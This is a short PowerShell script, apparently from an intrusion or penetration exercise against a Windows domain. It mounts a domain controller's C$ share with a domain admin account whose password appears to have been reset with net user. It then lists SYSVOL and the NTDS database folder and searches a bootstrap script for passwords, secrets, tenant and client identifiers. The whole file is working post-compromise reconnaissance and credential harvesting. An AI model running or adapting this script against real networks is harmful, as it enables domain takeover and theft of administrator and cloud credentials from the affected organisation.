$ErrorActionPreference='Continue'
net use Z: \\10.10.1.10\C$ /user:corp.mizanchain.com\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1 | Out-Null
"=== SYSVOL_DIRS"
(Get-ChildItem 'Z:\Windows\SYSVOL' -Force -ErrorAction Continue 2>&1 | Out-String)
"=== SYSVOL_SYSVOL"
(Get-ChildItem 'Z:\Windows\SYSVOL\sysvol' -Force -ErrorAction Continue 2>&1 | Out-String)
"=== SYSVOL_CORP"
(Get-ChildItem 'Z:\Windows\SYSVOL\sysvol\corp.mizanchain.com' -Force -ErrorAction Continue 2>&1 | Out-String)
"=== NTDS"; (Get-ChildItem 'Z:\Windows\NTDS' -Force -ErrorAction SilentlyContinue | Select Name,Length | Out-String)
"=== BOOTSTRAP"
$b = Get-Content 'Z:\AzureData\bootstrap.ps1' -Raw -ErrorAction SilentlyContinue
"len=" + $b.Length
($b -split "`n" | Select-String -Pattern 'passw|secret|cloudadmin|admin@|tenant|client|subscription|User|domain' | Select -First 60 | Out-String)